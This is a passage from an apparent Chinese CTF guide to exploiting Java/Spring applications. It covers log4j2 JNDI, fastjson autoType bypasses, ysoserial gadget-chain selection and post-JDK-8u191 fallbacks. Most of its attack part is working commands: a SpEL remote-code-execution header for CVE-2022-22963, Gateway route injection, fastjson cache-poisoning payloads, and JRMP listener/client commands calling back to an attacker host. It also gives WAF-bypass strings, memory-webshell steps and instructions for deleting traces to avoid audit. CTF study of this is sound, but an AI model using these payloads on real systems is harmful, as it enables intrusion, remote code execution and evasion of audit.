二阶面常被忽略：日志行本身没有求值，但日志被管理端页面/报表/告警系统**渲染**时，`${…}` 可能在下游的模板引擎里被求值。判据是把 `${7*7}` 打进 UA，过一会儿去看管理端有没有出现 `49`。这条路的深度在 [web-springboot-thymeleaf-ssti.md](knowledge/web-springboot-thymeleaf-ssti.md)。

失败特征的读法：目标完全无回连 → 2.16+ 或 message lookup 被关；LDAP 侧只看到 bind、没有后续 HTTP 请求 → `trustURLCodebase=false` 生效，改走本地 factory 或 `javaSerializedData`；LDAP 连都不连 → 出口被封或 WAF 拦了 `${`。

### 6. fastjson autoType 的四道门槛

fastjson 的版本史就是一部"黑名单 vs 绕过"的对抗史。CTF 里不需要背 payload，需要的是**看到版本号就知道还剩哪条路**。

| 版本档 | 机制变化 | 还能怎么打 | 判据 |
| --- | --- | --- | --- |
| `≤1.2.24` | 没有 autoType 概念，`@type` 无条件生效 | `JdbcRowSetImpl` → JNDI；`TemplatesImpl` → 字节码（需 `Feature.SupportNonPublicField`） | 任意 `@type` 都被实例化 |
| `1.2.25–1.2.41` | 引入 `autoTypeSupport`（默认 false）+ 黑名单；`TypeUtils.loadClass` 会剥掉首字符 `L`/`[` | 类名前缀绕过：`Lcom.sun.rowset.JdbcRowSetImpl;` | 报 `autoType is not support` |
| `1.2.42–1.2.46` | 黑名单改存 hash；双写 `LL` 被修 | `[` 前缀与部分数组包装；`1.2.45` 起补 mybatis 类 | 同上，需换写法 |
| `1.2.47` | 缓存机制可被投毒 | `{"@type":"java.lang.Class","val":"目标类"}` 先把目标塞进 `Mappings` 缓存，后续引用命中缓存跳过检查（**不需要开 autoTypeSupport**） | 缓存命中后无报错 |
| `1.2.62–1.2.66` | 补 xbean `JndiConverter`、`AutoCloseable` 跳板 | 第三方 gadget（xbean、c3p0 等） | 取决于 classpath |
| `1.2.68–1.2.79` | 引入 `safeMode`；`expectClass` 对齐；黑名单加 `AutoCloseable`/`Runnable`/`Readable` | 依赖 `expectClassFlag`：当调用方用 `parseObject(body, X.class)` 且 X 是接口/宽类型时，`@type` 只需与 X 兼容即可通过——`AutoCloseable` 这类 JDK 接口被当作"万能 expectClass" | 报 `safeMode not support autoType` 说明 safeMode 开了，此档全灭 |
| `1.2.80–1.2.82` | 上述三个接口被移出可用集合 | 转向 `Throwable`/`Exception`（同样在 `Mappings` 缓存、且是 `Serializable` 子类） | 需要具体 sink 的 expectClass |
| `1.2.83+` | 修 `CVE-2022-25845`；1.x 只做安全修复 | 基本只剩第三方 gadget + 显式 `autoTypeSupport=true` | 建议直接放弃，转 Jackson 或别的入口 |
| `fastjson2` | 模型重写 | 需 `JSONReader.Feature.SupportAutoType` 显式开启 | 默认不解析 `@type` |

`expectClass` 是理解 1.2.68 之后所有绕过的钥匙，它同时是限制和缺口：

- 限制面：应用写 `JSON.parseObject(body, User.class)` 时，`@type` 指定的类必须是 `User` 的子类型，攻击者不能随便指。
- 缺口面：如果第二个参数是 `Object.class`、接口、或宽泛的基类，那么"兼容"的判定就极松；`AutoCloseable`/`Throwable` 这类 JDK 接口之所以被反复使用，就是因为它们有大量"能干活"的实现类在 `Mappings` 缓存里。

错误文案是最可靠的版本指纹：`autoType is not support. xxx` 说明处于黑名单/关闭态（1.2.25+）；`safeMode not support autoType` 说明 safeMode 已开（1.2.68+，此档 `@type` 面彻底死亡）；`@type` 被静默忽略、当成普通字段返回，说明不是 fastjson 或已经是 fastjson2。探测时用一个"必然不存在但格式合法"的类名，比对文案差异，不要用会触发执行的类。

与 Jackson 的关键差异：Jackson 只做"实例化 + 调 setter/getter"，没有 classpath 黑名单（2.10 前只有手写 `SubTypeValidator`），但它要求字段可见性，`_bytecodes` 这类私有字段写不进去，所以 Jackson 侧几乎只走 JNDI 型 setter（`JdbcRowSetImpl.dataSourceName`）。fastjson 侧则因为能直接写私有字段而多出 `TemplatesImpl` 这条"无出网"路径。两边的对照与 gadget 清单见 [web-fastjson-jackson.md](knowledge/web-fastjson-jackson.md)。

### 7. ysoserial 链上限与 8u191 之后的三条回退

链选型的真正约束只有三个：**JDK 版本**、**classpath 上有什么**、**能不能出网**。先把 ysoserial 的链按 JDK 上限排开，再谈绕过。

| 链名 | 依赖 | JDK 上限 | 何时选它 |
| --- | --- | --- | --- |
| `URLDNS` | 无 | 全版本 | 只验证"反序列化点存在"，不发命令 |
| `CommonsCollections1` | cc 3.1–3.2.1 | < 8u71 | 老 JDK 8/7 的首选 |
| `CommonsCollections3` | cc 3.1 | < 8u71 | 同 CC1，走 `InstantiateTransformer` |
| `CommonsCollections5` | cc 3.1 | < 8u76 | 8u76 起 `BadAttributeValueExpException.readObject` 不再对非 String 调 `toString` |
| `CommonsCollections6` | cc 3.1–3.2.1 | 8 全系（8u71/8u191/8u311 均可） | **黑盒首选**，不依赖 `TemplatesImpl` |
| `CommonsCollections7` | cc 3.1 | 8 全系 | CC6 不可用时的等价替代（`Hashtable`） |
| `CommonsCollections2` / `4` | cc4 4.0 | 8 全系 | 目标只有 commons-collections4 |
| `CommonsBeanutils1` | commons-beanutils + commons-logging | 8 全系 | classpath 上有 beanutils 时最稳，Shiro 场景首选 |
| `Groovy1` | groovy 2.x | 依赖 `AnnotationInvocationHandler` 旧语义，8u71 后失效 | 目标引了 Groovy |
| `Spring1` / `Spring2` | spring-core/beans + commons-logging | 8 早期可用，8u71 后不稳 | 目标就是 Spring 老版本 |
| `Jdk7u21` | 无 | ≤ 7u21（7u25 已修） | 极老 JDK 7 |
| `Jdk8u20` | 无 | 仅 8u20 附近 | 版本恰好命中 |
| `Rome` | rome 1.0 | 8 全系，但需 `TemplatesImpl` | 目标有 rome |
| `BeanShell1` | bsh | 8 全系 | 目标有 bsh |
| `JRMPClient` | 无 | 8 全系（含 8u191+） | 需要二次下发或绕本地 classpath |
| `C3P0` | c3p0 | 8 全系，需远程可取的类 | 目标有 c3p0 且能出网 |

三点容易记错的：

- **`CommonsBeanutils1` 不依赖 `commons-collections`**：ysoserial 用 `String.CASE_INSENSITIVE_ORDER` 填 `BeanComparator` 的 comparator，避开了 `ComparableComparator`。所以"目标没有 cc3 但有 beanutils"时，CC6 打不了，CB1 能打。反过来，beanutils 1.9.4 前后内部实现有变动，命中率要实测，别把它当万能。
- **JDK 17 上生成 payload 需要 `--add-opens`**：ysoserial 要在运行时反射写 `TemplatesImpl` 的私有字段，17 的强封装会直接抛 `InaccessibleObjectException`。生成端加 `--add-opens java.base/java.lang=ALL-UNNAMED`，与目标端 JDK 无关。
- **CC6 与 CC1 的差别不在"能不能执行"，而在"靠哪个 `readObject` 触发"**：CC1 走 `AnnotationInvocationHandler`（8u71 改了它的 `readObject`），CC6 走 `HashSet`/`HashMap` 的 `hashCode`。所以 8u71 之后不要浪费时间调 CC1。

8u191 之后的核心事实是**两段式收紧**：

- 8u121 起：RMI 的 `com.sun.jndi.rmi.object.trustURLCodebase` 默认 `false`。
- 8u191 起：LDAP 的 `com.sun.jndi.ldap.object.trustURLCodebase` 默认 `false`。

它们关掉的只是"**从远程 codebase 拉 ReferenceFactory 的 class**"这一个动作，不是 JNDI 本身。于是有三条回退，按成功率排序：

**① 本地 factory（首选）**。`Reference` 的 `factory` 指向目标 JVM 里**已经存在**的类，JNDI 会直接 `Class.forName` 拿本地类并实例化，不涉及下载。Tomcat 环境的 `org.apache.naming.factory.BeanFactory` 是标准跳板；把它换成 `javax.el.ELProcessor` 之后，`forceString` 让任意 setter 名映射到 `eval`，表达式即命令。这条路的限制只有"目标是不是 Tomcat（或 classpath 上有没有等价的 BeanFactory）"。

**② LDAP `javaSerializedData`**。LDAP 服务端在 entry 里返回 `javaSerializedData` 属性，客户端会 `readObject` 它——这是目标端的反序列化，天然不受 codebase 约束。要求目标 classpath 上有链（CC6/CB1）。后续 JDK 用 `com.sun.jndi.ldap.object.trustSerialData`（默认值与生效版本以 Oracle release notes 为准）关这条；关掉之后回到 ①。

**③ JRMP 回连**。`JRMPClient` 作为反序列化 payload 投递，目标反序列化时按 payload 里的地址回连攻击者的 `JRMPListener`，listener 再把真正的 gadget 序列化下发。关键在于 `UnicastRemoteObject.readObject` 不校验 codebase，所以 8u191+ 依然成立；代价是**必须能出站 TCP**，且中间不能有只放行 80/443 的出口策略。

选型顺序可以压成一句话：**能出网且 classpath 未知 → JRMP；不能出网但目标有 JDK 反序列化点 → LDAP `javaSerializedData`；两者都不行 → 本地 factory 打 Tomcat EL**。如果连 JNDI 入口都没有（比如只是 Shiro 的 `readObject`），直接回到链表，不用考虑 8u191——那个限制只属于 JNDI。

### 8. 时效性：当前版本窗口与失效分层

Java 侧的"老知识"失效得很不均匀：同一篇 2022 年的文章里，有的段落今天仍然一字不改地有效，有的已经被默认值改死。下面按"今天还能不能用"分层，年份与版本是判断依据。

| 分层 | 条目 | 依据 |
| --- | --- | --- |
| **仍然成立**（2022 年披露，2026 年仍未失效） | Spring4Shell（`CVE-2022-22965`，2022）在 JDK 9+ + 外部 Tomcat WAR 部署 + Spring < 5.3.18/< 5.2.20 时可打；`CVE-2022-22963`（2022）的 `spring.cloud.function.routing-expression` 在 3.1.6/3.2.2 之前有效；Shiro 硬编码默认 key（`CVE-2016-4437`，2016 年披露后长期存在）仍在大面积部署中；Actuator `/env`+`/refresh` 在 Boot 2.5 及更早、且 exposure 放开时完全可用 | 官方公告的修复版本未再变动；这些问题属"配置/版本"而非默认安全 |
| **条件可用**（2023–2025 年仍有命中） | fastjson `1.2.47` 缓存投毒（需目标未开 safeMode）；`1.2.68` 的 `expectClass` 缺口；`log4j2` 的本地 factory 与 `java:comp/env`（需 JNDI lookup 未被显式禁用，或能改配置）；Gateway `CVE-2022-22947`（3.1.0/3.0.0–3.0.6） | 依赖目标的具体开关，不是"版本一到就死" |
| **窗口收窄** | `log4j2` message lookup（2.16.0 起默认关）；`CVE-2021-44228` 原始 `${jndi:ldap://…}`（2.17.2+ 基本只剩配置注入）；`CVE-2024-38816`/`38819`（WebMvc/WebFlux 函数式静态资源路径穿越，需特定 `RouterFunction` 写法）；`CVE-2024-37084`（Spring Cloud Data Flow，需该组件在场）；`CVE-2025-41253`（Gateway SpEL 读环境变量，需能写路由定义）；`CVE-2025-22223`（Spring Security 泛型方法注解定位，信息面偏多）；`CVE-2025-41235`（Gateway 信任不可信 `X-Forwarded-For`，需前置代理链） | 官方已发修复版本，只对未升级实例有效 |
| **已失效**（2023 年后新建实例基本不命中） | `CC1`/`CC3`/`CC5` 在新 JDK 上；`Jdk7u21`；`fastjson ≤1.2.24` 之外的"裸 `@type`"；`log4j2` 2.16+ 的消息内 lookup；`shiro` CBC 填充预言在改用 GCM 之后 | 官方改了默认行为或 `readObject` 语义 |
| **仅历史题** | `CVE-2023-20861/20862/20863`（2023，SpEL DoS，只值一次 500）；`CVE-2025-22228`（2025，BCrypt 未限长，属 DoS/侧信道）；纯 `URLDNS` 当 RCE 用 | 影响面窄，CTF 里只在"验证链路"时出现 |

按年份排一遍，能看到攻防重心在往哪里挪：**2023** 年是 SpEL 的拒绝服务与 Actuator 小修补（`CVE-2023-20861/20862/20863`）；**2024** 年转向函数式 Web 的静态资源路径穿越与数据处理组件（`CVE-2024-38816`/`38819`、`CVE-2024-37084`）；**2025** 年集中 Gateway 与 Spring Security 的信任边界问题（`CVE-2025-41235`/`41253`、`CVE-2025-22223`、`CVE-2025-22228`）；**2026** 年上述默认值（消息 lookup 关闭、safeMode 默认、`trustURLCodebase=false`）没有回退迹象，所以本文的判断以它们仍然生效为前提——若官方发布新的默认行为变更，以 release notes 为准。2023 年之后出的题，考点已经从"找 payload"变成"判默认值 + 找配置写入点"。

判断"这篇老文章还能不能照抄"的三问：**目标 JDK 是不是 8u191+？目标框架版本在不在修复版本之前？那个开关（safeMode / enableJndiLookup / exposure / autoTypeSupport）有没有被显式打开？** 三问里只要有一问答不上来，就回到 Triage 阶段重新建面，别硬套 payload。

## 攻击链与解题流程

Java 题的流程与 Pwn 相反：不是"先找漏洞再想办法利用"，而是"**先把可用入口和可用链列成笛卡尔积，再逐个排除**"。下面七步是固定顺序，跳步的代价通常是打到一个已经修掉的入口上。

### Step 1：建面：版本、组件、暴露端点

**目的**：把"目标是什么"变成一张可排除的表——Spring 大版本、JDK 大版本、Web 容器、Actuator 是否暴露、classpath 上有什么。

**命令**：

```bash
# 1) 指纹：错误页、静态资源版本号、favicon、默认错误 JSON 结构
curl -s -i "http://TARGET/" | head -40
curl -s "http://TARGET/actuator" ; curl -s "http://TARGET/actuator/health"
# 2) Spring 特有指纹：Whitelabel Error Page / 默认 404 JSON / 静态资源 hash
curl -s "http://TARGET/does-not-exist-$$" | grep -Ei "whitelabel|timestamp|status|error|path"
# 3) 管理端口常见位置
for p in 8081 9090 8090 8000 9000; do curl -s -m 2 "http://TARGET:$p/actuator/env" -o /dev/null -w "$p %{http_code}\n"; done
# 4) 依赖线索：/actuator/mappings、/actuator/beans、报错栈里的包名
curl -s "http://TARGET/actuator/mappings" | head -c 2000
```

**失败分支**：主站全 404 但 `/actuator/health` 有响应 → 管理端口在别的端口或 base-path 被改，扫端口而不是扫路径；返回统一 JSON 错误页 → 可能是网关层拦的，看响应头 `Server`/`Via`；`/actuator` 403 → exposure 开了但被 Security 拦，此时转去看有没有未授权的子路径（`/actuator/health/**` 常被放行）。

### Step 2：判定入口类型：表达式、绑定、反序列化、配置

**目的**：四类入口的利用方式完全不同，先归类能省掉一半无用功。

**命令**：

```bash
# 表达式型：报错里出现 SpEL/OGNL/EL 的类名，或参数被当作表达式求值
curl -s "http://TARGET/api?name=%23%7B7*7%7D" | grep -o "49" | head -1
# 绑定型：Spring4Shell 的探测（只读，不写文件）
curl -s -i "http://TARGET/" -H "suffix: %>//" -H "c1: Runtime" -H "c2: <%"
# 反序列化型：base64 cookie / Content-Type 里的序列化魔数
curl -s -i "http://TARGET/" -H "Cookie: rememberMe=AAAA"
# 配置型：Actuator 写入口是否可用
curl -s -i -X POST "http://TARGET/actuator/env" -H "Content-Type: application/json" --data '{"name":"x","value":"y"}'
```

**失败分支**：表达式探测返回原样字符串 → 参数没进表达式引擎，换参数名或换入口；Spring4Shell 探测返回 400 且日志里出现 `Invalid property 'class.module'` → 版本已修复或在 JDK 8/内嵌容器；`rememberMe=AAAA` 没有 `Set-Cookie: deleteMe` → 不是 Shiro 或 Cookie 名被改；`/env` 返回 405 → Boot 2.6+，转 Gateway/Jolokia 端点。

### Step 3：表达式入口落地：SpEL / EL / OGNL

**目的**：在拿到"某参数被当成表达式"的证据后，用最小代价换到命令执行，并确认出网与回显能力。

**命令**：

```bash
# Spring Cloud Function（CVE-2022-22963）：header 即表达式
curl -s -i "http://TARGET/functionRouter" \
  -H "spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec(new String[]{\"id\"})" \
  -H "Content-Type: text/plain" --data "x"
# Gateway（CVE-2022-22947）：写路由 → 刷新 → 触发
curl -s -X POST "http://TARGET/actuator/gateway/routes/x" -H "Content-Type: application/json" \
  --data '{"uri":"http://example.org","filters":[{"name":"AddResponseHeader","args":{"name":"X-R","value":"#{7*7}"}}]}'
curl -s -X POST "http://TARGET/actuator/gateway/refresh"
curl -s -i "http://TARGET/actuator/gateway/routes/x" | grep -i "X-R"
```

**失败分支**：22963 返回 500 且栈里是 `SpelEvaluationException` → 表达式语法或 `T()` 被 `SimpleEvaluationContext` 限制（只读上下文不支持类型引用），改用 `new java.lang.ProcessBuilder` 的等价写法或换入口；返回 404 → 端点不是 `/functionRouter`，从 `/actuator/mappings` 里找真实映射；Gateway 写入 201 但刷新 404 → `gateway` 端点未暴露；刷新成功但响应头没值 → 表达式在路由**匹配后**才求值，需要真的请求一次该路由。

### Step 4：反序列化入口落地：Shiro / fastjson / RMI-JMX

**目的**：把"存在反序列化点"变成"key/版本/链"三个确定值。

**命令**：

```bash
# Shiro：用候选 key 加密无害 principal，看是否还回 deleteMe
python3 shiro_probe.py --url "http://TARGET/" --key "kPH+bIxk5D2deZiIxcaaaA==" --user test
# fastjson：用不存在的类名比对错误文案，判版本档
curl -s "http://TARGET/api" -H "Content-Type: application/json" --data '{"@type":"java.lang.NoSuchClass12345","x":1}'
# RMI/JMX：看 registry 与 connector 是否裸露
curl -s "http://TARGET/" -o /dev/null -w "%{http_code}\n"; nmap -p 1099,1090,9010 TARGET
```

**失败分支**：Shiro 一直回 `deleteMe` → key 不在字典里，转 Shiro-721（CBC 填充预言）或放弃；fastjson 返回 `autoType is not support` → 版本在 1.2.25+，走 1.2.47 缓存投毒或 `expectClass`；返回 `safeMode not support autoType` → safeMode 已开，此路不通，转 Jackson；RMI 端口开着但 `list` 报 `Connection refused` → 需要 `--add-opens` 的 JDK 或 JMX 认证已开。

### Step 5：链选择与上限判定

**目的**：在"JDK 版本 + classpath + 出网"三约束下选出一条能真正执行的链，而不是把字典全打一遍。

**命令**：

```bash
# 生成端：JDK 17 需要 opens；先只做 DNS 验证链路
java --add-opens java.base/java.lang=ALL-UNNAMED -jar ysoserial.jar URLDNS "http://UNIQUE.dnslog.example" > /tmp/p.bin
# 目标端能出网时的二次下发
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 1099 CommonsCollections6 "id"
java -jar ysoserial.jar JRMPClient "ATTACKER:1099" > /tmp/jrmp.bin
# 依赖探测：从 heapdump / 报错 / 依赖清单确认 cc/beanutils/groovy 是否存在
strings -a heapdump.hprof | grep -E "commons-collections|commons-beanutils|groovy|xbean" | sort -u
```

**失败分支**：链执行后响应超时、无回连 → 命令阻塞了反序列化线程，命令本身可能已执行（去查文件/看 DNS，不要以为失败）；`ClassNotFoundException` → 换链，不要重试同一条；`InvalidClassException` 的 `serialVersionUID` 不匹配 → 目标依赖版本与生成端不一致，按报错里的版本号换 jar；`InaccessibleObjectException` 出现在**目标端** → 目标 JDK 17+ 且链需要反射写私有字段，改走 JNDI 本地 factory。

### Step 6：无回显验证与回显

**目的**：Java 题绝大多数入口无回显，必须先用带外通道确认"命令真的执行了"，再解决"看到输出"。

**命令**：

```bash
# 带外确认：DNS 最便宜，HTTP 次之，TCP 最贵但最可靠
curl -s "http://TARGET/api" -H "Content-Type: application/json" \
  --data '{"@type":"java.net.Inet4Address","val":"UNIQUE.dnslog.example"}'
# 回显：把命令输出拼进异常，触发 500 页面
curl -s -i "http://TARGET/api" --data '{"@type":"java.lang.AutoCloseable","val":"..."}'
# 落文件到 web 目录再取
curl -s "http://TARGET/upload/out.txt"
```

**失败分支**：DNS 没来但目标明显执行了 → 目标禁 DNS 出站，改用 HTTP 反连或写文件；文件写不进 web 目录 → 目录不可写或路径未知，改用 `/tmp` + 二次读取；异常回显被统一错误页吞掉 → 换 `AddResponseHeader` 型回显或直接上内存马（见 Step 7）。

### Step 7：持久化与清理

**目的**：CTF 里通常只需要一次稳定执行；但如果需要反复取数据（或比赛允许），注册一个内存 shell 比反复打 gadget 更省事。

**命令**：

```bash
# 先确认容器类型：Tomcat 才有 Valve/Filter 型；Spring Boot 内嵌同样有 Filter
curl -s -i "http://TARGET/" | grep -i "^server:"
# 内存马落地后，用一个固定 header 触发，避免重复打反序列化
curl -s "http://TARGET/anything" -H "X-C: id"
# 清理：删掉写入的路由/属性，避免留下可被审计的痕迹
curl -s -X DELETE "http://TARGET/actuator/gateway/routes/x"
curl -s -X POST "http://TARGET/actuator/refresh"
```

**失败分支**：内存马注册成功但请求不触发 → 过滤器顺序或 URL 匹配写错，用 `/actuator/mappings` 确认注册结果；Tomcat 的 `StandardContext` 写入报 `IllegalStateException` → 容器已启动完成，需要 `addServlet` 而非替换 `context`；重启后失效 → 内存马本就不持久，这是预期，不是失败。

## 常见变体与绕过

### 变体 1：JDK 8 上没有 `class.module`，Spring4Shell 不成立

`module` 是 JDK 9 引入的属性，JDK 8 的 `Class` 上根本没有它，所以 `class.module.classLoader…` 在 8 上连属性路径都解析不了。JDK 8 对应的是 `class.classLoader`，而它从 `CVE-2010-1622` 起就在 `CachedIntrospectionResults` 的黑名单里，Spring 3.0.3 之后一律拒绝。结论：JDK 8 上看到"数据绑定 RCE"的题，不要套 Spring4Shell，去找业务 bean 的嵌套属性（`user.address.xxx` 这类可控对象图），或者干脆换入口。

### 变体 2：Spring4Shell 的日志落地参数变形

标准打法改的是 `AccessLogValve` 的 `pattern`/`suffix`/`prefix`/`directory`/`fileDateFormat`。变形点有三个：`directory` 指到 `webapps/ROOT` 之外可写的目录时，文件能写但取不到，判据是响应 200 而访问 404；`fileDateFormat` 被设为自定义值会让文件名可预测性下降，用 `%{c2}i` 走私时要把 `c2` 头带在**写日志的那次请求**上，而不是设置属性的请求上；`suffix` 写成 `.jsp` 但容器禁止 JSP 在该目录解析（`conf/web.xml` 的 `jsp` servlet mapping 被删）时，文件在但不能执行，看响应是不是被当静态文件返回。

### 变体 3：CVE-2022-22963 的 header 与 Content-Type 组合

header 名大小写不敏感，但中间设备的规则常只匹配小写，所以大写变形（`Spring.Cloud.Function.Routing-Expression`）有时能过 WAF 而仍然被 Spring 接受。真正的坑在 `Content-Type`：`FunctionRouter` 只处理能映射到 function 的请求，`text/plain` 与 `application/json` 都可以，但 `multipart/form-data` 会先被 multipart 解析器吃掉，表达式进不去。失败特征是 404（路由没映射）与 500（表达式执行但语法错）——两者的区分决定你改路径还是改表达式。

### 变体 4：Actuator `/env` 写入口被 2.6 关掉之后

Boot 2.6 起 `POST /actuator/env` 默认 405，需要 `management.endpoint.env.post.enabled=true`。此时不要死磕：同一次暴露里通常还有 `/actuator/gateway`（SpEL）、`/actuator/jolokia`（MBean）、`/actuator/configprops`（读结构，配合 `/actuator/heapdump` 读值）。另一个思路是找应用自己的"改配置"接口——很多后台管理页有"修改系统参数"功能，写入的键名可控时效果等价于 `/env`。

### 变体 5：Shiro 的 Cookie 名、路径与 SameSite

`rememberMe` 的 Cookie 名可以在 `SimpleCookie` 配置里改，扫不到就试 `rememberMe`、`remember-me`、`shiroRememberMe`。路径也常被限制为 `/admin` 之类，此时向根路径发 cookie 不带，得先探出登录页路径。`Secure` 标记意味着只能走 HTTPS。判据仍然是响应里有没有 `deleteMe`：修改的是"发到哪"，不是"能不能解"。

### 变体 6：Shiro 无 key 的填充预言（Shiro-721）

`CVE-2019-12422` 的前提是 CBC + 服务端对"填充错误"与"反序列化错误"给出可区分的响应（状态码、响应体长度、耗时任一稳定差异）。做法是拿一个**合法登录 cookie** 当密文基底，逐字节篡改 IV/前块恢复明文，再伪造 `SimplePrincipalCollection` 达到"以任意用户登录"，而不是直接 RCE——要 RCE 还得在恢复出的明文结构里塞 gadget，代价很高。判据：大量请求下响应差异是否稳定；如果所有错误都返回同一个 500 页面，这条路径直接放弃，回去爆 key。

### 变体 7：log4j2 的"显式 pattern 求值"

2.16 关掉的是**消息**里的 lookup，不是 pattern 里的。如果应用/配置里写了 `%m{lookups}` 或自定义 `PatternLayout`，而攻击者能改配置（Actuator `logging.config`、JMX `reloadByURL`、写 `log4j2.xml`），lookup 仍然会求值。所以"2.16 之后 log4j2 完全没用"是错的：**能改配置就还能打**，只是从"一个 UA 头"退化成"一次配置写入"。

### 变体 8：log4j2 的参数化日志与 ThreadContext

`log.info("user={}", input)` 在 2.16 之前同样会把 `input` 里的 `${…}` 求值，因为 lookup 发生在 message 格式化之后。`ThreadContext.put("k", userInput)` 再在 pattern 里引用 `${ctx:k}` 也是注入面。判据是把 `${7*7}` 塞进**任何会被记录的字段**（用户名、订单号、URL、Referer），然后看管理端/日志回显里有没有 `49`——不要只试 UA。

### 变体 9：fastjson 的 `L`/`[` 前缀与缓存投毒的组合

1.2.25–1.2.41 的绕法是类名前缀：`Lcom.sun.rowset.JdbcRowSetImpl;`（JVM 类型描述符写法），1.2.42 起对 `L`/`[` 的处理收紧。1.2.47 的绕法完全不同——先用 `{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"}` 让目标类进入 `Mappings` 缓存，再在同一次或后续解析里用普通 `@type` 命中缓存，检查被跳过。判据是第一条报文不报错、第二条成功触发；如果第一条就报 `autoType is not support`，说明版本不在 1.2.47 附近。

### 变体 10：`parseObject` 与 `parse` 的 expectClass 差异

`JSON.parseObject(body)`（无目标类型）与 `JSON.parseObject(body, User.class)` 走不同的检查路径。前者在 1.2.68+ 受 safeMode 全量限制；后者的 `@type` 只需与 `User` 兼容。所以同一版本下"接口 A 打不动、接口 B 打得动"是正常的，不要因为一个接口失败就判定版本不可打。探测时把两个接口都试一遍，比对错误文案。

### 变体 11：Jackson 的多态类型与 `@class`

Jackson 默认不解析类型信息，必须显式 `enableDefaultTyping`/`activateDefaultTyping` 或字段上有 `@JsonTypeInfo`。开启后键名是 `@class`（不是 `@type`），值可以是数组形式 `["com.sun.rowset.JdbcRowSetImpl", {...}]`。Jackson 侧几乎只走 JNDI 型 setter（`dataSourceName`），因为私有字段写不进去；判据是 `@class` 被当成普通字段忽略，或报 `Unexpected token`。

### 变体 12：内嵌 Tomcat 上的 Spring4Shell 替代面

Spring Boot 可执行 jar 里没有 `conf/server.xml` 的 `AccessLogValve`，`class.module.classLoader.resources.context.parent.pipeline` 这条链大概率走不通。但内嵌容器仍可通过 Actuator 改 `server.tomcat.*` 属性（需 `/refresh` 且版本支持），或改用"写 `logging.config` 指向恶意 logback 配置"这类与容器无关的落地。判据：`/actuator/env` 能写但访问不到 `localhost_access_log` 文件，就是走了这条岔路。

### 变体 13：Thymeleaf 预处理与 SpEL 的边界

Thymeleaf 的 `__${expr}__` 是**预处理**，在模板解析期求值，早于变量替换；Spring EL 在 `th:*` 属性里由 `StandardEvaluationContext` 求值。两者都能 RCE，但入口不同：前者要能控制模板内容（SSTI），后者要能控制表达式文本（如 Gateway 路由）。判据：`__${7*7}__` 返回 `49` 说明是预处理；`${7*7}` 在属性里返回 `49` 说明是 EL。详见 [web-springboot-thymeleaf-ssti.md](knowledge/web-springboot-thymeleaf-ssti.md)。

### 变体 14：JNDI 的 WAF 绕过与高版本分片

`${jndi:ldap://…}` 被拦时，2.15 之前的经典绕法是嵌套 lookup：`${${lower:j}ndi:…}`、`${${::-j}${::-n}${::-d}${::-i}:…}`。2.15 之后嵌套被限制，这条路基本关闭。另一类"绕过"不是语法而是**协议**：`ldaps://`、`rmi://`、`dns://` 里前两者要目标能出站到对应端口，`dns://` 只能带外确认。8u191 之后无论怎么编码，`trustURLCodebase=false` 都在，编码只能过 WAF，不能过 JDK。

## 工具与脚本模板

| 工具 | 用途 | 关键参数/说明 |
| --- | --- | --- |
| `ysoserial` | 生成 Java 反序列化 payload | JDK 17 生成端加 `--add-opens java.base/java.lang=ALL-UNNAMED`；先 `URLDNS` 验证链路 |
| `ysoserial` 的 `JRMPListener` | 二次下发 | `JRMPClient` 只负责回连，真正 gadget 由 listener 下发 |
| `marshalsec` | 起 LDAP/RMI 服务 | `LDAPRefServer`/`RMIRefServer`，8u191+ 只能配合本地 factory 或 `javaSerializedData` |
| JNDI 利用框架（`JNDIExploit`/`JNDI-Injection-Exploit`） | 一键起 LDAP+HTTP 并生成多种 payload | 内置 Tomcat `BeanFactory` + EL 的本地 factory 模式 |
| `shiro_attack` / Shiro 系列工具 | 爆 key、生成 rememberMe | 内置常见 100+ key；先跑"仅检测 key"模式 |
| `jadx` / `CFR` / `procyon` | 反编译 jar 找 gadget 与版本 | CFR 对高版本 class 兼容更好；`javap -p -c` 看字段与方法签名 |
| `jdeps` / `mvn dependency:tree` | 依赖树 | 本地能拿到源码/构建文件时最准 |
| `arthas` | 线上诊断 | `sc -d` 找类、`jad` 反编译、`ognl` 执行表达式（需能 attach） |
| `jmap` / `jcmd` | 堆转储 | `jmap -dump:format=b,file=heap.hprof <pid>`，配合 `strings` 找 key/密码 |
| `strings` | 从 hprof/jar 提字符串 | JDK 8 的 `char[]` 用 `strings -el`，JDK 9+ compact strings 用 `strings` |
| `unzip -l` / `zipinfo` | 列 jar 内容 | 比解压后再 `find` 快，适合远程拿不到源码时 |
| `ffuf` / `feroxbuster` | 端点与路径爆破 | 打 Actuator 时带 `-mc all`，405/403 也是信息 |
| `dig` + 自建 DNS | 带外确认 | 用唯一子域区分每次尝试，避免缓存误判 |
| `docker` + `tomcat`/`spring` 镜像 | 本地复现 | 版本要精确对齐目标（5.3.17 vs 5.3.18 是生死线） |

### 脚本 A：离线扫 jar 目录，给出链候选

只读本地文件、不联网。把目标 lib 目录或解压后的 `BOOT-INF/lib` 指给它，输出"能打哪些链"。

```python
#!/usr/bin/env python3
# 用法: python3 scan_jars.py /path/to/lib
import sys, zipfile
from pathlib import Path

RULES = [
    ("org/apache/commons/collections/", "CommonsCollections1/3/5/6/7 (cc3)"),
    ("org/apache/commons/collections4/", "CommonsCollections2/4 (cc4)"),
    ("org/apache/commons/beanutils/", "CommonsBeanutils1"),
    ("org/codehaus/groovy/", "Groovy1"),
    ("org/springframework/aop/", "Spring1/Spring2"),
    ("bsh/", "BeanShell1"),
    ("com/mchange/v2/c3p0/", "C3P0"),
    ("com/sun/org/apache/xalan/internal/", "TemplatesImpl 可用（CC2/4、Rome）"),
    ("org/apache/logging/log4j/core/", "log4j2，检查版本再决定 lookup 面"),
    ("com/alibaba/fastjson/", "fastjson，检查版本档"),
]

def scan(root: Path):
    found = {}
    for jar in root.rglob("*.jar"):
        try:
            with zipfile.ZipFile(jar) as zf:
                names = zf.namelist()
        except zipfile.BadZipFile:
            continue
        for prefix, chain in RULES:
            if any(n.startswith(prefix) for n in names):
                found.setdefault(chain, []).append(jar.name)
    return found

def main():
    if len(sys.argv) != 2:
        print(__doc__ if __doc__ else "usage: scan_jars.py <dir>")
        sys.exit(2)
    root = Path(sys.argv[1])
    if not root.is_dir():
        print(f"not a directory: {root}")
        sys.exit(2)
    found = scan(root)
    if not found:
        print("[!] 未命中任何已知 gadget 前缀：考虑 JNDI / 表达式 / 内存马路线")
        return
